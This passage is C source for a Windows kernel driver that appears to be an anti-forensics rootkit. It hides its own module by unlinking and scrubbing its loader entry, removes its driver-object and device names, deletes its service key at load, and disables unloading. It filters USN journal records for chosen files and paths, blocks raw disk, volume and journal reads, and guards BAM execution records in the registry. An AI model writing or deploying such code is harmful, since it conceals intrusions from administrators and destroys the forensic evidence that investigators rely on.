    return IoCallDriver(ext->LowerDevice, Irp);
}

// ---------------------------------------------------------------------------------------------
// Control device

static void usn_unlink_list_entry(PLIST_ENTRY e) {
    if (e == NULL || e->Flink == NULL || e->Blink == NULL) return;
    PLIST_ENTRY f = e->Flink;
    PLIST_ENTRY b = e->Blink;
    if (f == e && b == e) return;
    if (f->Blink != e || b->Flink != e) return; // not consistently linked: leave untouched
    b->Flink = f;
    f->Blink = b;
    e->Flink = e;
    e->Blink = e;
}

// Unlinks this driver's LDR_DATA_TABLE_ENTRY from the kernel module lists at FINALIZE. Layout of
// the three leading LIST_ENTRYs is stable on x64 (load +0x00, memory +0x10, init +0x20). Self or
// already-unlinked entries are left alone; the pointer is cleared so a second call is a no-op.
#if USN_HIDE_DRIVER_MODULE
typedef struct _USN_LDR_LINKS {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
} USN_LDR_LINKS;

#if USN_SCRUB_LDR_NAMES
static int usn_ldr_buffer_plausible(const PVOID buf, USHORT byte_len);
#endif

static void usn_hide_driver_module(PDRIVER_OBJECT drv) {
    if (drv == NULL || drv->DriverSection == NULL) return;
    USN_LDR_LINKS* links = (USN_LDR_LINKS*)drv->DriverSection;
    usn_unlink_list_entry(&links->InLoadOrderLinks);
    usn_unlink_list_entry(&links->InMemoryOrderLinks);
    usn_unlink_list_entry(&links->InInitializationOrderLinks);
#if USN_SCRUB_LDR_NAMES
    // The orphaned LDR_DATA_TABLE_ENTRY stays in pool. Zero the contents of FullDllName and
    // BaseDllName (x64 layout: FullDllName at +0x48, BaseDllName at +0x58 since Windows 10 2004)
    // only after both UNICODE_STRINGs pass validation: buffers plausible kernel nonpaged memory,
    // even lengths, both names end in ".sys", FullDllName contains a backslash and BaseDllName is
    // exactly the case-insensitive tail after the last backslash. Any mismatch skips the scrub so
    // a shifted layout never writes through an unrelated pointer.
    PUNICODE_STRING full = (PUNICODE_STRING)((PUCHAR)links + 0x48);
    PUNICODE_STRING base = (PUNICODE_STRING)((PUCHAR)links + 0x58);
    int scrub_ok = 0;
    __try {
        USHORT flen = full->Length;
        USHORT blen = base->Length;
        PVOID fbuf = full->Buffer;
        PVOID bbuf = base->Buffer;
        if (usn_ldr_buffer_plausible(fbuf, flen) && usn_ldr_buffer_plausible(bbuf, blen) &&
            usn_ldr_names_valid((const usn_u16*)fbuf, flen, (const usn_u16*)bbuf, blen)) {
            scrub_ok = 1;
            for (USHORT i = 0; i < flen / sizeof(WCHAR); ++i) ((WCHAR*)fbuf)[i] = L'\0';
            for (USHORT i = 0; i < blen / sizeof(WCHAR); ++i) ((WCHAR*)bbuf)[i] = L'\0';
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) {
        scrub_ok = 0;
    }
    UNREFERENCED_PARAMETER(scrub_ok);
#endif
    drv->DriverSection = NULL;
}

#if USN_SCRUB_LDR_NAMES
// Plausible kernel string buffer: kernel-range address, even in-range length, and every page it
// spans is mapped and nonpaged (LDR name strings come from nonpaged pool; probing under SEH in
// the caller catches anything that still races with a free).
static int usn_ldr_buffer_plausible(const PVOID buf, USHORT byte_len) {
    if (buf == NULL || byte_len < 10u || byte_len > 0x400u || (byte_len & 1u) != 0) return 0;
    ULONG_PTR start = (ULONG_PTR)buf;
    ULONG_PTR end = start + (ULONG_PTR)byte_len;
    if (end < start) return 0;
    if (start < 0xFFFF800000000000ULL) return 0; // user-mode or non-canonical
    ULONG_PTR last_page = (end - 1u) & ~(ULONG_PTR)0xFFF;
    for (ULONG_PTR page = start & ~(ULONG_PTR)0xFFF;; page += 0x1000u) {
        if (!MmIsAddressValid((PVOID)page)) return 0;
        if (!MmIsNonPagedSystemAddressValid((PVOID)page)) return 0;
        if (page >= last_page) break;
    }
    return 1;
}
#endif
#endif

// Removes the control device name from the \Device directory while keeping the device object and
// its existing file handles alive. The explicit reference below keeps the object alive for the
// driver lifetime (rescan work items and pass-through dispatch still use the pointer). New opens
// of \Device\UsnSh0x<token> fail with STATUS_OBJECT_NAME_NOT_FOUND after FINALIZE.
#if USN_HIDE_CONTROL_DEVICE
static void usn_hide_control_device(void) {
    if (g_state.CtlDevice == NULL) return;
    ObfReferenceObject(g_state.CtlDevice); // hold the unnamed device for the driver lifetime
    ObMakeTemporaryObject(g_state.CtlDevice);
}
#endif

// Removes the DriverObject's \Driver\<service> name at FINALIZE. The extra reference keeps the
// object alive after its name is gone; dispatch, filter devices and the rescan work item still
// hold pointers to it.
#if USN_HIDE_DRIVER_OBJECT
static void usn_hide_driver_object(PDRIVER_OBJECT drv) {
    if (drv == NULL) return;
    // Scrub the DriverName text (\Driver\<service>) before the name leaves the namespace, so the
    // string does not linger in the object header or the DRIVER_OBJECT mirror.
    if (drv->DriverName.Buffer != NULL && drv->DriverName.Length >= 2 && drv->DriverName.Length <= 0x200 &&
        (drv->DriverName.Length & 1u) == 0 && KeGetCurrentIrql() == PASSIVE_LEVEL) {
        for (USHORT i = 0; i < drv->DriverName.Length / sizeof(WCHAR); ++i) drv->DriverName.Buffer[i] = L'\0';
    }
    ObfReferenceObject(drv); // unnamed DriverObject stays alive for dispatch and rescan work
    ObMakeTemporaryObject(drv);
}
#endif

// Captures DriverEntry's RegistryPath (the service key) so FINALIZE can remove it from the
// registry namespace without the caller having to pass the service name.
#if USN_HIDE_SERVICE_KEY
static WCHAR g_service_key_path[192];
static ULONG g_service_key_chars;

static void usn_capture_service_key(PUNICODE_STRING RegistryPath) {
    if (RegistryPath == NULL || RegistryPath->Buffer == NULL || RegistryPath->Length == 0) return;
    ULONG chars = (ULONG)(RegistryPath->Length / sizeof(WCHAR));
    const ULONG cap = (ULONG)(sizeof(g_service_key_path) / sizeof(g_service_key_path[0])) - 1u;
    if (chars > cap) chars = cap;
    while (chars > 0 && RegistryPath->Buffer[chars - 1] == L'\0') --chars;
    for (ULONG i = 0; i < chars; ++i) g_service_key_path[i] = RegistryPath->Buffer[i];
    g_service_key_path[chars] = L'\0';
    g_service_key_chars = chars;
}

static void usn_hide_service_key(void) {
    if (g_service_key_chars == 0 || KeGetCurrentIrql() != PASSIVE_LEVEL) return;
    UNICODE_STRING name;
    name.Buffer = g_service_key_path;
    name.Length = (USHORT)(g_service_key_chars * sizeof(WCHAR));
    name.MaximumLength = (USHORT)((g_service_key_chars + 1u) * sizeof(WCHAR));
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, &name, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE key = NULL;
    if (NT_SUCCESS(ZwOpenKey(&key, DELETE, &oa)) && key != NULL) {
        ZwDeleteKey(key);
        ZwClose(key);
    }
    // Scrub the captured registry path from driver .data so the service name cannot be read out
    // of pool/image memory after FINALIZE.
    for (ULONG i = 0; i < g_service_key_chars; ++i) g_service_key_path[i] = L'\0';
    g_service_key_chars = 0;
}
#endif

static NTSTATUS usn_handle_ioctl(ULONG code, PVOID buffer, ULONG in_len, ULONG out_len, ULONG_PTR* info) {
    *info = 0;
    switch (code) {
    case USN_IOCTL_ADD_FRNS:
    case USN_IOCTL_ADD_NAMES: {
        int names = (code == USN_IOCTL_ADD_NAMES);
        if (InterlockedCompareExchange(&g_state.Finalized, 0, 0) != 0) return STATUS_INVALID_DEVICE_STATE;
        if (buffer == NULL || in_len == 0 || (in_len & (USN_IOCTL_ELEMENT_SIZE - 1u)) != 0 ||
            in_len > USN_IOCTL_MAX_BATCH * USN_IOCTL_ELEMENT_SIZE) {
            return STATUS_INVALID_PARAMETER;
        }
        KIRQL irql;
        KeAcquireSpinLock(&g_state.Lock, &irql);
        for (ULONG off = 0; off < in_len; off += USN_IOCTL_ELEMENT_SIZE) {
            u64 v = usn_rd64((const usn_u8*)buffer + off);
            if (names) name_table_insert(&g_state, v, 1);
            else frn_table_insert(&g_state, v, 1);
        }
        KeReleaseSpinLock(&g_state.Lock, irql);
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    }
    case USN_IOCTL_FINALIZE: {
        LONG was_finalized = InterlockedExchange(&g_state.Finalized, 1);
        // Sealing also permanently disarms unload: sc stop cannot re-expose journal history.
        InterlockedExchange(&g_state.UnloadArmed, 0);
        if (g_driver_object != NULL) {
            g_driver_object->DriverUnload = NULL;
#if USN_HIDE_DRIVER_MODULE
            if (!was_finalized) usn_hide_driver_module(g_driver_object);
#endif
#if USN_HIDE_DRIVER_OBJECT
            if (!was_finalized) usn_hide_driver_object(g_driver_object);
#endif
        }
#if USN_HIDE_CONTROL_DEVICE
        if (!was_finalized) usn_hide_control_device();
#endif
#if USN_HIDE_SERVICE_KEY
        if (!was_finalized) usn_hide_service_key();
#endif
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    }
    case USN_IOCTL_ARM_UNLOAD:
        if (InterlockedCompareExchange(&g_state.Finalized, 0, 0) != 0) return STATUS_INVALID_DEVICE_STATE;
        InterlockedExchange(&g_state.UnloadArmed, 1);
        if (g_driver_object != NULL) g_driver_object->DriverUnload = UsnDriverUnload;
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    case USN_IOCTL_GET_STATS:
        if (buffer == NULL || out_len < sizeof(usn_stats)) return STATUS_BUFFER_TOO_SMALL;
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    case USN_IOCTL_SET_ENABLE: {
        if (InterlockedCompareExchange(&g_state.Finalized, 0, 0) != 0) return STATUS_INVALID_DEVICE_STATE;
        if (buffer == NULL || in_len < sizeof(usn_u32)) return STATUS_INVALID_PARAMETER;
        usn_u32 v = usn_rd32((const usn_u8*)buffer);
        InterlockedExchange(&g_state.FilterEnabled, v != 0 ? 1 : 0);
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    }
    case USN_IOCTL_ADD_SUBSTR: {
        if (InterlockedCompareExchange(&g_state.Finalized, 0, 0) != 0) return STATUS_INVALID_DEVICE_STATE;
        if (buffer == NULL || in_len < 2u || in_len > USN_SUBSTR_MAX * 2u || (in_len & 1u) != 0) {
            return STATUS_INVALID_PARAMETER;
        }
        ULONG chars = in_len / 2u;
        const usn_u16* text = (const usn_u16*)buffer;
        for (ULONG i = 0; i < chars; ++i) {
            if (text[i] == 0) return STATUS_INVALID_PARAMETER;
        }
        KIRQL irql;
        KeAcquireSpinLock(&g_state.Lock, &irql);
        substr_insert(&g_state, text, chars);
        KeReleaseSpinLock(&g_state.Lock, irql);
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    }
    case USN_IOCTL_ADD_PATH: {
        if (InterlockedCompareExchange(&g_state.Finalized, 0, 0) != 0) return STATUS_INVALID_DEVICE_STATE;
        if (buffer == NULL || in_len < 4u || in_len > USN_PATH_MAX * 2u || (in_len & 1u) != 0) {
            return STATUS_INVALID_PARAMETER;
        }
        ULONG chars = in_len / 2u;
        const usn_u16* text = (const usn_u16*)buffer;
        for (ULONG i = 0; i < chars; ++i) {
            if (text[i] == 0) return STATUS_INVALID_PARAMETER;
        }
        if (text[0] != L'\\' && text[0] != L'/') return STATUS_INVALID_PARAMETER;
        KIRQL irql;
        KeAcquireSpinLock(&g_state.Lock, &irql);
        path_rule_insert(&g_state, text, chars);
        KeReleaseSpinLock(&g_state.Lock, irql);
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    }
    case USN_IOCTL_SET_POLICY: {
        if (InterlockedCompareExchange(&g_state.Finalized, 0, 0) != 0) return STATUS_INVALID_DEVICE_STATE;
        if (buffer == NULL || in_len < sizeof(usn_u32)) return STATUS_INVALID_PARAMETER;
        usn_u32 flags = usn_rd32((const usn_u8*)buffer);
        InterlockedExchange(&g_state.PolicyFlags, (LONG)(flags & USN_POLICY_KNOWN_MASK));
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    }
    case USN_IOCTL_REFRESH:
        usn_rescan_volumes(g_driver_object);
        if (InterlockedExchange(&g_sweep_pending, 0) != 0) usn_sweep_raw_handles();
        usn_reap_pending();
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    case USN_IOCTL_SCAN_BAM: {
#if USN_BAM_GUARD
        return usn_scan_bam_report(buffer, out_len, info);
#else
        return STATUS_NOT_SUPPORTED;
#endif
    }
    case USN_IOCTL_QUEUE_DELETE: {
        if (buffer == NULL || in_len < 2u || in_len > USN_PATH_MAX * 2u || (in_len & 1u) != 0) {
            return STATUS_INVALID_PARAMETER;
        }
        ULONG chars = in_len / 2u;
        const usn_u16* text = (const usn_u16*)buffer;
        if (text[0] != (usn_u16)'\\') return STATUS_INVALID_PARAMETER;
        for (ULONG i = 0; i < chars; ++i) {
            if (text[i] == 0) return STATUS_INVALID_PARAMETER;
        }
        KIRQL irql;
        KeAcquireSpinLock(&g_state.Lock, &irql);
        LONG free_slot = -1;
        int duplicate = 0;
        for (ULONG i = 0; i < USN_REAP_SLOTS; ++i) {
            if (g_state.ReapLens[i] == 0) {
                if (free_slot < 0) free_slot = (LONG)i;
                continue;
            }
            if (g_state.ReapLens[i] != chars) continue;
            ULONG j = 0;
            while (j < chars && g_state.ReapPaths[i][j] == (WCHAR)text[j]) ++j;
            if (j == chars) { duplicate = 1; break; }
        }
        NTSTATUS qst = STATUS_SUCCESS;
        if (!duplicate) {
            if (free_slot < 0) {
                qst = STATUS_INSUFFICIENT_RESOURCES;
            } else {
                for (ULONG j = 0; j < chars; ++j) g_state.ReapPaths[free_slot][j] = (WCHAR)text[j];
                g_state.ReapPaths[free_slot][chars] = L'\0';
                g_state.ReapLens[free_slot] = chars;
                g_state.ReapGen[free_slot]++;
            }
        }
        KeReleaseSpinLock(&g_state.Lock, irql);
        if (qst == STATUS_SUCCESS) usn_reap_pending();
        *info = usn_copy_out_stats(buffer, out_len);
        return qst;
    }
    case USN_IOCTL_CLEAR: {
        if (InterlockedCompareExchange(&g_state.Finalized, 0, 0) != 0) return STATUS_INVALID_DEVICE_STATE;
        KIRQL irql;
        KeAcquireSpinLock(&g_state.Lock, &irql);
        for (ULONG i = 0; i < USN_FRN_SLOTS; ++i) g_state.Frns[i] = 0;
        for (ULONG i = 0; i < USN_NAME_SLOTS; ++i) g_state.Names[i] = 0;
        g_state.FrnTableUsed = 0;
        g_state.NameTableUsed = 0;
        for (ULONG i = 0; i < USN_SUBSTR_SLOTS; ++i) {
            g_state.Substrs[i][0] = L'\0';
            g_state.SubstrLen[i] = 0;
        }
        g_state.SubstrUsed = 0;
        for (ULONG i = 0; i < USN_PATH_SLOTS; ++i) {
            g_state.PathRules[i][0] = L'\0';
            g_state.PathLen[i] = 0;
        }
        g_state.PathUsed = 0;
        for (ULONG i = 0; i < USN_AUTO_PATH_SLOTS; ++i) {
            g_state.AutoPaths[i][0] = L'\0';
            g_state.AutoPathLen[i] = 0;
        }
        g_state.AutoPathUsed = 0;
        g_state.TaintCursor = 0;
        for (ULONG i = 0; i < USN_PID_SLOTS; ++i) g_state.TaintedPids[i] = 0;
        for (ULONG i = 0; i < USN_REAP_SLOTS; ++i) {
            g_state.ReapPaths[i][0] = L'\0';
            g_state.ReapLens[i] = 0;
            g_state.ReapGen[i]++;
        }
        KeReleaseSpinLock(&g_state.Lock, irql);
        *info = usn_copy_out_stats(buffer, out_len);
        return STATUS_SUCCESS;
    }
    default:
        return STATUS_INVALID_DEVICE_REQUEST;
    }
}

static NTSTATUS UsnCtlDispatch(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_SUCCESS;
    ULONG_PTR info = 0;

    switch (sp->MajorFunction) {
    case IRP_MJ_CREATE:
        info = FILE_OPENED;
        break;
    case IRP_MJ_CLEANUP:
    case IRP_MJ_CLOSE:
        break;
    case IRP_MJ_DEVICE_CONTROL:
        status = usn_handle_ioctl(sp->Parameters.DeviceIoControl.IoControlCode,
                                  Irp->AssociatedIrp.SystemBuffer,
                                  sp->Parameters.DeviceIoControl.InputBufferLength,
                                  sp->Parameters.DeviceIoControl.OutputBufferLength,
                                  &info);
        break;
    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    Irp->IoStatus.Information = info;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

static NTSTATUS UsnRawIo(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    PUSN_FILTER_EXT ext = (PUSN_FILTER_EXT)DeviceObject->DeviceExtension;
    if (ext == NULL || ext->Magic != USN_FILTER_MAGIC || ext->LowerDevice == NULL) {
        Irp->IoStatus.Status = STATUS_INVALID_DEVICE_STATE;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INVALID_DEVICE_STATE;
    }
    if (g_state.FilterEnabled != 0 && Irp->RequestorMode == UserMode) {
        PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(Irp);
        PFILE_OBJECT fo = sp->FileObject;
        int deny = 0;
#if USN_LOCK_RAW_DISK
        if (ext->Kind == USN_FILTER_KIND_RAW_DISK) {
            InterlockedIncrement64(&g_state.RawDiskBlocked);
            deny = 1;
        }
#endif
        if (!deny && ext->Kind == USN_FILTER_KIND_VOLUME && fo != NULL &&
            (sp->MajorFunction == IRP_MJ_READ || sp->MajorFunction == IRP_MJ_WRITE)) {
#if USN_LOCK_RAW_JOURNAL
            if (usn_is_raw_journal_stream(fo)) {
                InterlockedIncrement64(&g_state.RawJournalBlocked);
                deny = 1;
            } else
#endif
#if USN_LOCK_RAW_VOLUME
            if (fo->FileName.Length == 0 && fo->RelatedFileObject == NULL) {
                InterlockedIncrement64(&g_state.RawVolumeBlocked);
                deny = 1;
            }
#endif
        }
        if (deny) {
            Irp->IoStatus.Status = STATUS_ACCESS_DENIED;
            Irp->IoStatus.Information = 0;
            IoCompleteRequest(Irp, IO_NO_INCREMENT);
            return STATUS_ACCESS_DENIED;
        }
    }
    IoSkipCurrentIrpStackLocation(Irp);
    return IoCallDriver(ext->LowerDevice, Irp);
}

static NTSTATUS UsnDispatch(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    if (DeviceObject == g_state.CtlDevice) return UsnCtlDispatch(DeviceObject, Irp);
    PIO_STACK_LOCATION sp = IoGetCurrentIrpStackLocation(Irp);
    if (sp->MajorFunction == IRP_MJ_FILE_SYSTEM_CONTROL) return UsnFsControl(DeviceObject, Irp);
    if (sp->MajorFunction == IRP_MJ_CREATE) return UsnFsCreate(DeviceObject, Irp);
    if (sp->MajorFunction == IRP_MJ_READ || sp->MajorFunction == IRP_MJ_WRITE ||
        sp->MajorFunction == IRP_MJ_DEVICE_CONTROL) {
        return UsnRawIo(DeviceObject, Irp);
    }
    return UsnPassThrough(DeviceObject, Irp);
}

static NTSTATUS usn_create_control_device(PDRIVER_OBJECT drv) {
    UNICODE_STRING dev_name;
    RtlInitUnicodeString(&dev_name, USN_DEVICE_NAME);
    PDEVICE_OBJECT dev = NULL;
    NTSTATUS status = IoCreateDevice(drv, 0, &dev_name, FILE_DEVICE_UNKNOWN,
                                     FILE_DEVICE_SECURE_OPEN, FALSE, &dev);
    if (!NT_SUCCESS(status) || dev == NULL) return status;
    dev->Flags &= ~DO_DEVICE_INITIALIZING;
    g_state.CtlDevice = dev;
    return STATUS_SUCCESS;
}

static void usn_release_all(void) {
#if USN_BAM_GUARD
    if (InterlockedCompareExchange(&g_bam_registered, 0, 1) == 1) {
        CmUnRegisterCallback(g_bam_cookie);
    }
#if USN_BAM_LINEAGE
    if (InterlockedCompareExchange(&g_lineage_registered, 0, 1) == 1) {
        PsRemoveLoadImageNotifyRoutine(UsnLoadImageNotify);
    }
#endif
#endif
#if USN_BAM_LINEAGE
    if (InterlockedCompareExchange(&g_proc_notify_registered, 0, 1) == 1) {
        PsSetCreateProcessNotifyRoutine(UsnProcessNotify, TRUE);
    }
#endif
    KeWaitForSingleObject(&g_volume_mutex, Executive, KernelMode, FALSE, NULL);
    ULONG count = g_filter_count;
    for (ULONG i = count; i > 0; --i) {
        PDEVICE_OBJECT dev = g_filter_devices[i - 1];
        g_filter_devices[i - 1] = NULL;
        if (dev == NULL) continue;
        PUSN_FILTER_EXT ext = (PUSN_FILTER_EXT)dev->DeviceExtension;
        if (ext != NULL && ext->LowerDevice != NULL) IoDetachDevice(ext->LowerDevice);
        IoDeleteDevice(dev);
    }
    g_filter_count = 0;
    InterlockedExchange(&g_state.VolumesAttached, 0);
    KeReleaseMutex(&g_volume_mutex, FALSE);

    if (g_state.CtlDevice != NULL) {
        IoDeleteDevice(g_state.CtlDevice);
        g_state.CtlDevice = NULL;
    }
    if (g_state.Frns != NULL) {
        ExFreePoolWithTag(g_state.Frns, (ULONG)USN_POOL_TAG);
        g_state.Frns = NULL;
        g_state.Names = NULL;
    }
    if (g_upcase_table != NULL) {
        ExFreePoolWithTag(g_upcase_table, (ULONG)USN_POOL_TAG);
        g_upcase_table = NULL;
    }
    if (g_cover_templates != NULL) {
        ExFreePoolWithTag(g_cover_templates, (ULONG)USN_POOL_TAG);
        g_cover_templates = NULL;
    }
    InterlockedExchange(&g_cover_template_count, 0);
}

static VOID UsnDriverUnload(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    InterlockedExchange(&g_unloading, 1);
#if USN_AUTO_RESCAN_MS > 0
    usn_stop_rescan();
#endif
#if USN_PNP_NOTIFY
    if (g_pnp_notification != NULL) {
        IoUnregisterPlugPlayNotification(g_pnp_notification);
        g_pnp_notification = NULL;
    }
#endif
    usn_release_all();
}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
#if USN_HIDE_SERVICE_KEY
    usn_capture_service_key(RegistryPath);
    // Delete the service key immediately at DriverEntry instead of waiting for FINALIZE. The
    // driver is already loaded at PASSIVE_LEVEL here, so the SCM/registry never sees a persistent
    // UsnSh* service entry. usn_hide_service_key also scrubs the captured path; the FINALIZE call
    // remains as a no-op fallback (g_service_key_chars == 0 after this).
    usn_hide_service_key();
#else
    UNREFERENCED_PARAMETER(RegistryPath);
#endif

    g_driver_object = DriverObject;
    KeInitializeSpinLock(&g_state.Lock);
    KeInitializeMutex(&g_volume_mutex, 0);
    g_state.FilterEnabled = 1;
    g_state.Finalized = 0;

    g_cover_templates = (usn_cover_template*)ExAllocatePool2(
        POOL_FLAG_NON_PAGED, sizeof(usn_cover_template) * USN_COVER_MAX_TEMPLATES, (ULONG)USN_POOL_TAG);
    if (g_cover_templates == NULL) return STATUS_INSUFFICIENT_RESOURCES;
    memset(g_cover_templates, 0, sizeof(usn_cover_template) * USN_COVER_MAX_TEMPLATES);
    g_cover_template_count = 0;

    SIZE_T table_bytes = ((SIZE_T)USN_FRN_SLOTS + (SIZE_T)USN_NAME_SLOTS) * sizeof(u64);
    u64* tables = (u64*)ExAllocatePool2(POOL_FLAG_NON_PAGED, table_bytes, (ULONG)USN_POOL_TAG);
    if (tables == NULL) return STATUS_INSUFFICIENT_RESOURCES;
    memset(tables, 0, table_bytes);
    g_state.Frns = tables;
    g_state.Names = tables + USN_FRN_SLOTS;

    g_upcase_table = (WCHAR*)ExAllocatePool2(POOL_FLAG_NON_PAGED, 65536u * sizeof(WCHAR),
                                             (ULONG)USN_POOL_TAG);
    if (g_upcase_table == NULL) {
        usn_release_all();
        return STATUS_INSUFFICIENT_RESOURCES;
    }
    for (ULONG c = 0; c < 65536u; ++c) {
        if (c >= 0xD800u && c <= 0xDFFFu) g_upcase_table[c] = (WCHAR)c; // keep surrogate halves
        else g_upcase_table[c] = RtlUpcaseUnicodeChar((WCHAR)c);
    }
#if USN_BAM_GUARD
    // Registered after the upcase table exists: the callback folds value-name basenames through it.
    UNICODE_STRING bam_altitude;
    RtlInitUnicodeString(&bam_altitude, USN_BAM_ALTITUDE);
    if (NT_SUCCESS(CmRegisterCallbackEx(usn_registry_callback, &bam_altitude, DriverObject, NULL,
                                        &g_bam_cookie, NULL))) {
        InterlockedExchange(&g_bam_registered, 1);
    }
#if USN_BAM_LINEAGE
    // Lineage guard: resolves \SystemRoot and the 26 drive-letter aliases once, then watches
    // user-mode image loads. Not fatal if a notify cannot register (the guard still covers
    // everything the rule tables match).
    usn_init_systemroot_target();
    usn_init_drive_aliases();
    if (NT_SUCCESS(PsSetLoadImageNotifyRoutine(UsnLoadImageNotify))) {
        InterlockedExchange(&g_lineage_registered, 1);
    }
    if (NT_SUCCESS(PsSetCreateProcessNotifyRoutine(UsnProcessNotify, FALSE))) {
        InterlockedExchange(&g_proc_notify_registered, 1);
    }
#endif
#endif

    for (ULONG i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; ++i) DriverObject->MajorFunction[i] = UsnPassThrough;
    DriverObject->MajorFunction[IRP_MJ_CREATE] = UsnDispatch;
    DriverObject->MajorFunction[IRP_MJ_CLOSE] = UsnDispatch;
    DriverObject->MajorFunction[IRP_MJ_CLEANUP] = UsnDispatch;
    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = UsnDispatch;
    DriverObject->MajorFunction[IRP_MJ_FILE_SYSTEM_CONTROL] = UsnDispatch;
    DriverObject->MajorFunction[IRP_MJ_READ] = UsnDispatch;
    DriverObject->MajorFunction[IRP_MJ_WRITE] = UsnDispatch;
    // Unload stays disarmed (NULL) until USN_IOCTL_ARM_UNLOAD is accepted before finalize.
    DriverObject->DriverUnload = NULL;

    NTSTATUS status = usn_create_control_device(DriverObject);
    if (!NT_SUCCESS(status)) {
        usn_release_all();
        return status;
    }

    ULONG attached = usn_rescan_volumes(DriverObject);
#if USN_REQUIRE_VOLUME
    if (attached == 0) {
        usn_release_all();
        return STATUS_DEVICE_NOT_CONNECTED;
    }
#endif
    UNREFERENCED_PARAMETER(attached);
#if USN_AUTO_RESCAN_MS > 0
    usn_start_rescan();
#endif
#if USN_PNP_NOTIFY
    if (IoRegisterPlugPlayNotification(EventCategoryDeviceInterfaceChange,
            PNPNOTIFY_DEVICE_INTERFACE_INCLUDE_EXISTING_INTERFACES,
            (PVOID)&g_volume_interface_guid, DriverObject, UsnPnpNotify, NULL,
            &g_pnp_notification) != STATUS_SUCCESS) {
        g_pnp_notification = NULL;
    }
#endif
    return STATUS_SUCCESS;
}
